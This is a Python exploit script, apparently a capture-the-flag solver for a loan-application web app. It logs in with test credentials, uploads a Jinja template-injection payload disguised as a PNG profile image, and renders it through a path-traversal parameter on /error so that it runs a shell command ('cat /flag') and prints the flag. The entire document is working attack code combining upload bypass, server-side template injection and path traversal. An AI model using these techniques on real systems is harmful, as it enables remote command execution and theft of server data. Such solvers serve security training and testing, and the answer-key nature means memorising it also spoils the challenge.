import sys, re, uuid, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
op.open(base + '/login', urllib.parse.urlencode({'username': 'test', 'password': 'test'}).encode()).read()
# upload a Jinja template as the profile image, then include it through /error?error_type=
name = 'x%s.html' % uuid.uuid4().hex[:8]
tpl = b"{{ cycler.__init__.__globals__.os.popen('cat /flag').read() }}"
b = uuid.uuid4().hex
fields = {'name': 'John', 'lastname': 'Doe', 'email': 'john@example.com', 'loan_amount': '10000', 'loan_term_months': '60', 'monthly_payment': '212.47'}
body = b''
for k, v in fields.items():
    body += f'--{b}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode()
body += f'--{b}\r\nContent-Disposition: form-data; name="image_profile"; filename="{name}"\r\nContent-Type: image/png\r\n\r\n'.encode() + tpl + f'\r\n--{b}--\r\n'.encode()
req = urllib.request.Request(base + '/update_profile', body, {'Content-Type': 'multipart/form-data; boundary=' + b})
op.open(req).read()
out = op.open(base + '/error?error_type=' + urllib.parse.quote('../images/' + name)).read().decode()
m = re.search(r'FLAG\{[^}]+\}', out)
print(m.group(0) if m else out); sys.exit(0 if m else 1)
